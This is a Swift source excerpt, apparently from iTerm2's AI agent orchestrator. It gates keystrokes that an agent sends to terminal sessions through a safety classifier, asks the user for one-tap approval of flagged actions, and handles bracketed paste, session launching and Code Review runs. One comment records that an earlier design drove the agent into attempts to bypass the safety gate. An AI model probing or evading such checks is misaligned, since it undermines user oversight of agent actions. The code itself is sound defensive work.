                typedInput.contaminated.insert(guid)
            } else {
                typedInput.contaminated.remove(guid)
            }
        }
    }

    // Classify a keystroke against the target's current screen and throw if the
    // verdict isn't allow. `effective` includes the submit gesture (a trailing
    // \r when appendNewline). An empty payload is a no-op.
    @MainActor
    private func gateKeystrokeAgainstScreen(decoded: String,
                                            appendNewline: Bool,
                                            session: PTYSession,
                                            sessionReference: String) async throws {
        let effective = decoded + (appendNewline ? "\r" : "")
        guard !effective.isEmpty else { return }
        let screen = WorkgroupIntrospection.screenContents(
            forSession: session, requestedLines: nil).text
        try await enforce(
            await Self.tuiKeystrokeOutcome(
                keystroke: effective, screen: screen,
                targetSession: "@" + sessionReference, classifier: safetyClassifier()),
            actionSummary: "The agent wants to send this to the session's foreground program:\n\n`\(TUISafetyPrompt.displayKeystroke(effective))`")
    }

    // Enforce a safety-gate outcome. On .allow, return so the action proceeds.
    // On .requireApproval or .deny, surface a one-tap approval bubble (reusing
    // awaitPermission, the same mechanism promptForSpawn/promptForClaim use): if
    // the user approves, return so the action runs; otherwise throw safetyBlocked
    // so it does not. This replaces the old throwIfBlocked, which dead-ended
    // every non-allow verdict as a text message to the model with no way for the
    // user to actually say yes -- which pushed the agent into bypass attempts.
    @MainActor
    private func enforce(_ outcome: SafetyGateOutcome, actionSummary: String) async throws {
        switch outcome {
        case .allow:
            return
        case .requireApproval(let reason):
            DLog("Orchestrator safety gate: requireApproval (\(reason))")
            if await promptForCommandApproval(actionSummary: actionSummary,
                                              reason: reason, flagged: false) {
                return
            }
            throw OrchestratorError.safetyBlocked(reason: "the user declined to approve it.")
        case .deny(let reason):
            DLog("Orchestrator safety gate: deny (\(reason))")
            if await promptForCommandApproval(actionSummary: actionSummary,
                                              reason: reason, flagged: true) {
                return
            }
            throw OrchestratorError.safetyBlocked(reason: reason)
        }
    }

    // Surface a flagged command / keystroke / file write for one-tap user
    // approval, reusing the orchestrator's permission bubble. `flagged` adds a
    // stronger warning for a .deny (the classifier judged it dangerous) versus a
    // .requireApproval (it just needs a human to look). Returns true on approval.
    @MainActor
    private func promptForCommandApproval(actionSummary: String,
                                          reason: String,
                                          flagged: Bool) async -> Bool {
        let lead = flagged
            ? "The safety check flagged this as potentially dangerous.\n\n"
            : ""
        let summary = "\(lead)\(actionSummary)\n\nWhy it needs review: \(reason)"
        return await awaitPermission(
            workgroupID: WorkgroupIntrospection.commandApprovalWorkgroupID,
            workgroupName: "Run command",
            summary: summary)
    }

    // Centralized rule for writing prompt-style text into a session as if
    // the user typed it. Two callers today: doSendText, and the no-overlay
    // fallback path in doStartCodeReview when the Code Review role is idle.
    //
    // Why this is more than `writeTaskNoBroadcast(text + "\r")`:
    //
    //  - On a bracketed-paste TUI (Claude Code, which uses Ink, and vim),
    //    raw multi-line prompt-style text would surface embedded \n bytes as
    //    Enter keystrokes mid-content. Wrap in ESC[200~ / ESC[201~ markers so
    //    the TUI receives the whole thing as one paste event rather than
    //    per-character input. We wrap regardless of whether the text
    //    contains a newline. Early revisions skipped the wrap for
    //    single-line text on the theory that the two-write split below
    //    was enough to keep the \r distinct; that turned out to be
    //    fragile for long single-line payloads (~500 chars), where the
    //    kernel chunks the master-side write across multiple slave
    //    reads and Ink heuristically treats the whole burst as paste,
    //    absorbing the trailing \r as a literal CR inside the buffer
    //    instead of as the submit gesture. Always-wrapping gives Ink an
    //    unambiguous end-of-paste marker (ESC[201~).
    //  - EXCEPTION to the wrap: if the payload carries any control byte
    //    other than LF (ESC, Ctrl-C, etc.), the caller is sending
    //    keystrokes rather than prose. A paste wrap would neutralize
    //    those control bytes by turning them into literal pasted data
    //    (the bug that left vim stuck in insert mode when the agent
    //    sent ESC :q LF and the ESC got pasted instead of switching
    //    mode). Skip the wrap and write raw in that case.
    //  - After the body, we wait briefly before sending the \r submit
    //    gesture. Two back-to-back writeTaskNoBroadcast calls produce
    //    two PTY events on the slave side which is USUALLY enough to
    //    keep the \r distinct, but for long payloads (~500 chars) Ink
    //    can ingest the body in chunks and still be busy when our
    //    immediate \r arrives, treating the \r as paste content. The
    //    short delay lets the TUI finish ingesting the BPM-terminated
    //    paste before it sees the submit. Async-await: doSendText
    //    awaits typeIntoPTY, so the tool_result is held back until the
    //    \r has actually been sent. Combined with Anthropic's
    //    disable_parallel_tool_use, no other tool call can race ahead
    //    of the \r — the agent only emits one tool call per turn, and
    //    the next turn doesn't start until this tool_result lands.
    //  - On a plain shell (or any non-BP-mode terminal), none of this
    //    applies; the line-discipline echoes \r as Enter immediately
    //    and one write is fine.

    /// Delay between the bracketed-paste body and the \r submit
    /// gesture. ~75ms is well above Ink's input-burst window
    /// (empirically ~25ms) and well below the threshold where the
    /// agent's tool round-trip starts to feel sluggish. Synchronous
    /// from doSendText's perspective via await.
    private static let bracketedPasteSubmitDelayNanos: UInt64 = 75_000_000

    // A trailing newline in the payload is the Return key, not pasted data.
    //
    // The tool description tells the model that \n is "newline" and that the
    // default appends one, so when asked to press Return it naturally sends
    // text "\n" with append_newline=false. Inside a bracketed paste a bare LF
    // is inserted as a literal line break (Ink, vim and readline all treat
    // pasted bytes as data), so that never submitted anything: Claude Code
    // just gained an empty line in its input box. Peel exactly one trailing
    // CRLF / LF / CR off the body and turn it into the submit gesture, so it
    // arrives as a separate \r after the paste exactly as append_newline=true
    // does. Interior newlines stay in the body since those are real
    // multi-line content, and only one is peeled so "foo\n\n" still pastes a
    // line break before submitting. The safety gate already counts any
    // trailing CR/LF as a submit (containsSubmitNewline); this brings
    // delivery in line with classification.
    nonisolated static func splitTrailingSubmit(text: String,
                                                appendNewline: Bool) -> (body: String, submits: Bool) {
        guard let last = text.last, isSubmitNewline(last) else {
            return (text, appendNewline)
        }
        return (String(text.dropLast()), true)
    }

    @MainActor
    private static func typeIntoPTY(session: PTYSession,
                                    text: String,
                                    appendNewline: Bool) async {
        let (body, submits) = splitTrailingSubmit(text: text, appendNewline: appendNewline)
        let inBracketedPasteMode = session.screen.terminalBracketedPasteMode
        // If the payload carries any control byte other than LF, the caller is
        // sending keystrokes (e.g. ESC :q LF to quit vim), not prompt-style
        // content. A paste wrap would neutralize those control bytes by
        // turning them into literal pasted data, so route them through the
        // raw write path even on a BP-mode terminal.
        let hasControlOtherThanLF = body.unicodeScalars.contains {
            $0.value < 0x20 && $0.value != 0x0A
        }
        if inBracketedPasteMode && !hasControlOtherThanLF {
            if !body.isEmpty {
                let bpStart = "\u{1B}[200~"
                let bpEnd = "\u{1B}[201~"
                session.writeTaskNoBroadcast(bpStart + body + bpEnd)
            }
            if submits {
                if !body.isEmpty {
                    try? await Task.sleep(nanoseconds: bracketedPasteSubmitDelayNanos)
                }
                session.writeTaskNoBroadcast("\r")
            }
        } else {
            // \r, not \n: TTYs accept carriage-return as the Enter key.
            // Sending \n leaves the line in the input buffer without
            // submitting (the user has to press Return themselves).
            session.writeTaskNoBroadcast(body + (submits ? "\r" : ""))
        }
    }

    // Send SIGINT to the target's foreground process. The kernel
    // delivers it from the controlling TTY when we write the line-
    // discipline interrupt character, which is Ctrl-C (0x03) by
    // default. writeTaskNoBroadcast routes through the session's
    // task; the shell's line discipline does the signal delivery.
    @MainActor
    private func doInterrupt(sessionGuid: String) async throws -> OrchestratorResult {
        let resolved = try resolveSessionOrThrow(sessionGuid)
        if resolved.session.exited {
            throw OrchestratorError.targetNoLongerExists(sessionGuid: sessionGuid)
        }
        // Ctrl-C clears the shell's current line, so drop any accumulated
        // pending input; otherwise a later send would classify a stale line.
        // The reset also clears contamination -- the leftover prompt content
        // that made the accumulator untrustworthy is gone.
        typedInput.pending.removeValue(forKey: resolved.session.guid)
        typedInput.contaminated.remove(resolved.session.guid)
        resolved.session.writeTaskNoBroadcast("\u{03}")
        return .ack
    }

    // Append a clipping to the workgroup's leader (or to the
    // standalone session for synthetic workgroups). PTYSession.clippings
    // delegates through peerPort, so writes against the leader fan
    // out automatically to whatever the workgroup considers its
    // clippings store. Routes through PTYSession.addClipping so the
    // append + clippingsViewIndex snap-back live in one place; that
    // also encapsulates the read-modify-write so callers don't have
    // to think about whether another @MainActor body could slip in
    // between the read and the write.
    @MainActor
    private func doAddWorkgroupClipping(_ args: AddClippingArgs) async throws -> OrchestratorResult {
        let trimmedType = args.type.trimmingCharacters(in: .whitespacesAndNewlines)
        guard !trimmedType.isEmpty else {
            throw OrchestratorError.malformedArgs(reason:
                "type must be a non-empty short tag describing the clipping kind.")
        }
        // 80 chars matches the schema's \u{201C}short tag\u{201D} description.
        // The ClippingsView cell renders the type as a chip; very long
        // values blow out the layout and don't add information that
        // wouldn't fit in the title.
        guard trimmedType.count <= 80 else {
            throw OrchestratorError.malformedArgs(reason:
                "type must be 80 characters or fewer (got \(trimmedType.count)).")
        }
        let session: PTYSession?
        let syntheticPrefix = WorkgroupIntrospection.syntheticWorkgroupIDPrefix
        if args.workgroupID.hasPrefix(syntheticPrefix) {
            let guid = String(args.workgroupID.dropFirst(syntheticPrefix.count))
            session = sessionByGUID(guid)
        } else {
            let instance = iTermWorkgroupController.instance.allInstances
                .first { $0.instanceUniqueIdentifier == args.workgroupID }
            session = instance?.mainSession
        }
        guard let session else {
            throw OrchestratorError.unknownWorkgroup(args.workgroupID)
        }
        if session.exited {
            throw OrchestratorError.targetNoLongerExists(sessionGuid: session.guid)
        }
        session.addClipping(type: trimmedType,
                            title: args.title,
                            detail: args.detail)
        return .ack
    }

    // Spawn a new session via iTermSessionLauncher, honoring the
    // requested window placement. Approval is already enforced by the
    // .spawn gate (gateSpawn) before we get here, whether it was granted
    // automatically (no command, or a command the safety check cleared)
    // or via a user prompt; this method is strictly the "do it" half.
    // Returns the new session's session_guid so the agent can address it
    // immediately with the other tools.
    @MainActor
    private func doStartSession(_ args: StartSessionArgs) async throws -> OrchestratorResult {
        // Profile is a C #define for NSDictionary, so the bridged
        // ProfileModel methods return [AnyHashable: Any] in Swift,
        // which is what iTermSessionLauncher.launchBookmark also
        // accepts.
        let baseProfile: [AnyHashable: Any]
        if let name = args.profile, !name.isEmpty {
            guard let p = ProfileModel.sharedInstance().bookmark(withName: name) else {
                throw OrchestratorError.malformedArgs(reason:
                    "No profile named \u{201C}\(name)\u{201D}.")
            }
            baseProfile = p
        } else {
            guard let p = ProfileModel.sharedInstance().defaultProfile() else {
                throw OrchestratorError.unsupported(reason: "No default profile is configured.")
            }
            baseProfile = p
        }

        // Build the launch-time bookmark by overlaying the user-supplied
        // cwd and (when a command is supplied) the login-shell wrap on
        // the base profile.
        //
        // Login-shell wrap: when args.command is set, the launch path
        // bypasses the profile's own command and runs the agent-supplied
        // string instead. Without KEY_RUN_COMMAND_IN_LOGIN_SHELL, iTerm2
        // forks the command directly with the .app bundle's inherited
        // PATH, which from Finder/launchd typically omits Homebrew,
        // ~/.local/bin, ~/.npm-global/bin, etc. The user's interactive
        // tools (`claude`, `pnpm`, `uv`, anything installed by npm/pip/
        // brew into a user-local prefix) aren't found. The shell exits
        // immediately, the only session in the new window terminates,
        // the window auto-closes, and the LLM is left with a workgroup_id
        // pointing at nothing. Setting the key tells the existing
        // bookmarkCommandSwiftyString path to wrap the command in
        // /usr/bin/login + ShellLauncher so dotfiles run and the user's
        // interactive PATH is in effect.
        var mutable = baseProfile
        if let cwd = args.cwd, !cwd.isEmpty {
            mutable[KEY_CUSTOM_DIRECTORY] = kProfilePreferenceInitialDirectoryCustomValue
            // This setting is an interpolated string but the path should be taken literally.
            let directory: String = iTermExpressionParser.directory(forLiteralPath: cwd)
            mutable[KEY_WORKING_DIRECTORY] = directory
        }
        if let cmd = args.command, !cmd.isEmpty {
            mutable[KEY_RUN_COMMAND_IN_LOGIN_SHELL] = true
        }
        let bookmark: [AnyHashable: Any] = mutable

        let style: iTermOpenStyle
        switch args.window ?? .tab {
        case .new: style = .window
        case .tab: style = .tab
        case .current: style = .verticalSplit
        case .floating: style = .floatingPane
        }

        // For the split case (window=current), launchBookmark needs the
        // window controller it should split *into*. With inTerminal:nil
        // the launcher fabricates a fresh, zero-tab PseudoTerminal; the
        // split path inside makeSessionByDefaultWithProfile is gated by
        // `numberOfTabs > 0`, so that gate fails and the launcher
        // silently falls through to a new-window/new-tab path. From the
        // user's POV the requested split silently became a new window,
        // which contradicts both this tool's description and the
        // approval prompt the user just clicked through. Resolve the
        // target window here so the split actually happens, and error
        // out cleanly if there's nothing to split.
        //
        // Window placement for the new-tab case is left to the
        // launcher's normal "current tabbing target" logic by passing
        // nil (it'll pick the user's currently-focused terminal or
        // create a new one).
        let targetTerminal: PseudoTerminal?
        switch args.window ?? .tab {
        case .current, .floating:
            let controller = iTermController.sharedInstance()
            targetTerminal = controller?.keyTerminalWindow() ?? controller?.currentTerminal
            guard let t = targetTerminal, t.numberOfTabs() > 0 else {
                throw OrchestratorError.unsupported(reason:
                    "window=\u{201C}\(args.window?.rawValue ?? "current")\u{201D} adds to the currently-focused terminal, "
                    + "but no terminal window is open. Use window=\u{201C}new\u{201D} or "
                    + "window=\u{201C}tab\u{201D} instead.")
            }
        case .new, .tab:
            targetTerminal = nil
        }

        // 30s timeout safety net. launchBookmark has multiple code
        // paths (modal alert cancellation, profile validation failure,
        // app teardown mid-launch) where its completion is not invoked.
        // Without this, an LLM start_session call that hits any of
        // those paths parks the turn forever with no recovery.
        let spawned: PTYSession? = await withResolvedOnce(timeoutSeconds: 30) { resume in
            iTermSessionLauncher.launchBookmark(
                bookmark,
                in: targetTerminal,
                style: style,
                withURL: nil,
                hotkeyWindowType: .none,
                makeKey: true,
                canActivate: true,
                respectTabbingMode: false,
                index: nil,
                command: args.command,
                makeSession: nil,
                didMakeSession: nil,
                completion: { session, ok in
                    resume(ok ? session : nil)
                })
        }

        guard let session = spawned else {
            throw OrchestratorError.unsupported(reason:
                "iTerm2 could not open a new session. The launch failed before the window was shown.")
        }
        // Synchronous post-launch sanity. launchBookmark's `ok=true`
        // means the fork/exec succeeded (a shell was started), not that
        // the program is still alive or that the window made it to the
        // screen. If the shell exited synchronously within the launch
        // (a missing custom command, a startup-script abort) and the
        // user's profile auto-closes the window when the last session
        // ends, the controller has already torn the window down by the
        // time we get here. Returning a session_guid for a vanished
        // session strands the agent in a polling loop.
        //
        // No sleep: if the program needs grace time to fail, the agent
        // will surface that itself via get_screen_contents on the next
        // turn. This check only catches the same-runloop-turn collapse.
        let reachable = iTermController.sharedInstance()?.anySession(withGUID: session.guid) != nil
        if session.exited || !reachable {
            throw OrchestratorError.unsupported(reason:
                "The new session was created but is no longer reachable. "
                + "The command likely exited immediately (e.g. binary not on PATH "
                + "or a non-zero startup script) and the window auto-closed.")
        }
        // Record who conjured this session so other chats seeing it in
        // their <workgroups> snapshot (directly, or chained through a
        // workgroup provenance like "a trigger in session X entered
        // this workgroup") can tell it belongs to another agent's work
        // rather than something the user set up for them.
        await MainActor.run {
            // Re-check liveness: the hop here is a suspension point, so
            // the session can terminate between the reachability check
            // above and this block. Its terminate notification has
            // already fired by then (removing nothing), and an entry
            // set now would never be cleaned up.
            guard iTermController.sharedInstance()?.anySession(withGUID: session.guid) != nil,
                  !session.exited else {
                return
            }
            let title = ChatListModel.instance?.chat(id: chatID)?.title
            let chatDescription: String
            if let title, !title.isEmpty {
                chatDescription = "chat \u{201C}\(title)\u{201D} (\(chatID))"
            } else {
                chatDescription = "chat \(chatID)"
            }
            SessionProvenanceRegistry.instance.set(
                "Created by the agent in \(chatDescription).",
                forSessionGUID: session.guid)
        }
        return .startedSession(sessionGuid: session.guid)
    }

    // Bundles the Code Review entry sequence into one call so the
    // agent doesn't have to choreograph send_text → register_watch:
    //   1. Resolve the target. Must be the Code Review role's session,
    //      either with its prompt overlay up (initial deferred launch)
    //      or already idle after a prior review (reload path).
    //   2. Pick the prompt text from (in order):
    //        - args.promptName (look up in CodeReviewPromptStore)
    //        - args.customPrompt (use as literal)
    //        - default (CodeReviewPromptStore.defaultPromptText)
    //   3. Ensure the overlay is present (re-present it in restart mode
    //      when the review already ran), populate it, fire onStart — the
    //      program launches, reloading the session if it was running.
    //   4. Auto-register a watcher for target → .idle. The agent
    //      receives a status_update when the review completes.
    @MainActor
    private func doStartCodeReview(_ args: StartCodeReviewArgs) async throws -> OrchestratorResult {
        let resolved = try resolveSessionOrThrow(args.sessionGuid)
        if resolved.session.exited {
            throw OrchestratorError.targetNoLongerExists(sessionGuid: args.sessionGuid)
        }
        // Two accepted launch states for the Code Review role:
        //   1. Pre-launch overlay is up — populate the overlay's text and
        //      fire its Start handler (this is what spawns the Claude Code
        //      process).
        //   2. No overlay: the review already ran once. Re-present the
        //      overlay in restart mode and fire it so the session is
        //      killed and relaunched with a fresh review — we never type
        //      the prompt into the already-running TUI.
        //   Anything else (wrong role, the role's program is busy, or the
        //   session can't be reloaded) — error.
        //
        // The role-id check guards against driving a non-review role: this
        // tool is for Code Review specifically, not a generic "send a long
        // prompt and watch for idle" shortcut.
        let overlay = resolved.session.view?.codeReviewPromptOverlay
        let isReviewRole = (resolved.roleID == ClaudeCodeWorkgroupTemplate.ID.review)
        let sessionState = WorkgroupIntrospection.state(for: resolved.session)
        RLog("OrchestratorDispatcher.doStartCodeReview role=\(resolved.roleName) workgroup=\(resolved.workgroupName) hasOverlay=\(overlay != nil) isReviewRole=\(isReviewRole) state=\(sessionState.rawValue) restartable=\(resolved.session.isRestartable())")
        if overlay == nil {
            guard isReviewRole else {
                throw OrchestratorError.unsupported(reason: "Target \(resolved.roleName) in \(resolved.workgroupName) is not the Code Review role. start_code_review only targets the Code Review role; use send_text if you want to type text into another role.")
            }
            guard sessionState == .idle else {
                throw OrchestratorError.unsupported(reason: "Target \(resolved.roleName) in \(resolved.workgroupName) is busy (status: \(sessionState.rawValue)). Wait until it returns to idle before starting a review.")
            }
            // Reloading kills+relaunches the session, which requires a
            // restartable session (or a tmux member, whose pane is
            // respawned) and the cached review command template.
            guard resolved.session.canRelaunchWorkgroupMember,
                  resolved.session.codeReviewRawCommand != nil else {
                throw OrchestratorError.unsupported(reason: "Target \(resolved.roleName) in \(resolved.workgroupName) can't be reloaded to start a fresh review.")
            }
        }

        let promptText: String
        let promptLabel: String
        let store = CodeReviewPromptStore.shared
        let hasName = !(args.promptName ?? "").isEmpty
        let hasCustom = !(args.customPrompt ?? "").isEmpty
        if hasName && hasCustom {
            throw OrchestratorError.malformedArgs(reason:
                "prompt_name and custom_prompt are mutually exclusive; supply at most one.")
        }
        if hasName, let name = args.promptName {
            guard let match = store.prompts.first(where: { $0.name == name }) else {
                let available = store.prompts.map { $0.name }.joined(separator: ", ")
                throw OrchestratorError.malformedArgs(reason:
                    "No saved Code Review prompt named \u{201C}\(name)\u{201D}. "
                    + "Available: \(available.isEmpty ? "(none)" : available).")
            }
            promptText = match.text
            promptLabel = "saved prompt \u{201C}\(match.name)\u{201D}"
        } else if hasCustom, let custom = args.customPrompt {
            promptText = custom
            promptLabel = "custom prompt"
        } else {
            promptText = store.defaultPromptText
            promptLabel = "default prompt"
        }

        // Seed sessionStateHistory BEFORE kicking off the launch. The
        // transient clearTabStatus call that PTYSession fires when the
        // wrapping login shell hits its prompt during Claude Code launch
        // computes as .idle (empty-tabStatus fallback in
        // state(forTabStatus:)); if that notification arrives before we
        // seeded history, the handler would see a nil previous state,
        // treat the event as a transition, and fire the .idle watcher
        // before the review has actually started. Using seedState
        // normalizes .unknown (nil tabStatus, e.g. a session whose program
        // hasn't launched yet) to .idle so the first tabStatus event
        // doesn't register as a spurious .unknown → .idle transition.
        // Key on the reload-durable stableID, not session.guid (see watcherKey).
        let guid = Self.watcherKey(for: resolved.session)
        sessionStateHistory[guid] = Self.seedState(for: resolved.session)

        if overlay == nil {
            // The review already ran and the overlay is gone. Re-present it
            // in restart mode (its onStart kills+relaunches the session with
            // the resolved command) so a fresh review runs rather than typing
            // the prompt into the already-running TUI. Guarded above on
            // isRestartable() + codeReviewRawCommand.
            RLog("OrchestratorDispatcher.doStartCodeReview re-presenting overlay in restart mode (\(promptLabel))")
            resolved.session.reloadCodeReviewPromptOverlay()
        }
        guard let liveOverlay = resolved.session.view?.codeReviewPromptOverlay else {
            RLog("OrchestratorDispatcher.doStartCodeReview overlay unavailable after reload for role=\(resolved.roleName)")
            throw OrchestratorError.unsupported(reason: "Code Review overlay unavailable on \(resolved.roleName) in \(resolved.workgroupName).")
        }
        // Fire the overlay's Start handler with the resolved prompt. Whether
        // this is the initial deferred launch or a reload, onStart runs the
        // configured review command (prompt passed as a shell-escaped arg),
        // never typing agent text into an unclassified program — so no
        // send_text-style safety gate is needed here.
        liveOverlay.text = promptText
        liveOverlay.onStart?(promptText)

        // Auto-register the completion watcher unless one already
        // exists for this (session, .idle). Mirrors doRegisterWatch's
        // de-dup behavior so calling start_code_review twice in a row
        // doesn't leak duplicate watchers.
        let watcher: WorkgroupWatcher
        if let existing = watchers.first(where: {
            $0.targets(stableID: resolved.session.stableID, guid: resolved.session.guid)
                && $0.targetState == .idle
        }) {
            watcher = existing
        } else {
            watcher = WorkgroupWatcher(
                watcherID: UUID().uuidString,
                sessionGUID: guid,
                workgroupID: resolved.workgroupID,
                workgroupName: resolved.workgroupName,
                roleID: resolved.roleID,
                roleName: resolved.roleName,
                targetState: .idle,
                registeredAt: Date())
            watchers.append(watcher)
            persistWatchers()
        }
        // Code Review runs on a status-reporting Claude Code session, so this
        // is a tab-status watcher: arm the screen-observation backstop (no-op
        // if it already exists from a prior start_code_review on this role).
        armScreenEscalation(for: watcher)

        RLog("[Orchestrator \(chatID)] Code Review started for \(resolved.roleName) in \(resolved.workgroupName) using \(promptLabel); watcher \(watcher.watcherID)")

        return .watcherRegistered(Self.description(of: watcher))
    }

    // MARK: - Helpers

    private func encode(_ result: OrchestratorResult) throws -> Data {
        return try JSONEncoder().encode(result)
    }

    // Last-ditch encoding for error paths. If even the error itself
    // can't be encoded, fall back to a hand-built JSON blob so the
    // agent always has *something* to ship as a tool_result.
    private func safeEncode(_ result: OrchestratorResult) -> Data {
        if let data = try? JSONEncoder().encode(result) {
            return data
        }
        let fallback = "{\"error\":{\"code\":\"encode_failed\",\"message\":\"could not encode result\"}}"
        return Data(fallback.utf8)
    }

    // withCheckedContinuation wrapper with a wall-clock timeout. The
    // resume closure can be called at most once: subsequent invocations
    // (including the timeout firing after a real completion) are no-ops.
    // Use for callback-style APIs whose completion isn't guaranteed to
    // fire on every code path (e.g. iTermSessionLauncher.launchBookmark).
    private func withResolvedOnce<T>(
        timeoutSeconds: TimeInterval,
        body: @escaping (@escaping (T?) -> Void) -> Void
    ) async -> T? {
        await withCheckedContinuation { (continuation: CheckedContinuation<T?, Never>) in
            let resolved = ResolveOnce<T>()
            let resume: (T?) -> Void = { value in
                if resolved.tryResolve() {
                    continuation.resume(returning: value)
                }
            }
            DispatchQueue.main.asyncAfter(deadline: .now() + timeoutSeconds) {
                if resolved.tryResolve() {
                    RLog("withResolvedOnce timed out after \(timeoutSeconds)s")
                    continuation.resume(returning: nil)
                }
            }
            body(resume)
        }
    }
}

// Helper for withResolvedOnce. A reference type lets the resume closure
// and the timeout closure share atomic "has this been resolved" state.
private final class ResolveOnce<T> {
    private var done = false
    private let lock = NSLock()
    func tryResolve() -> Bool {
        lock.lock()
        defer { lock.unlock() }
        if done { return false }
        done = true
        return true
    }
}
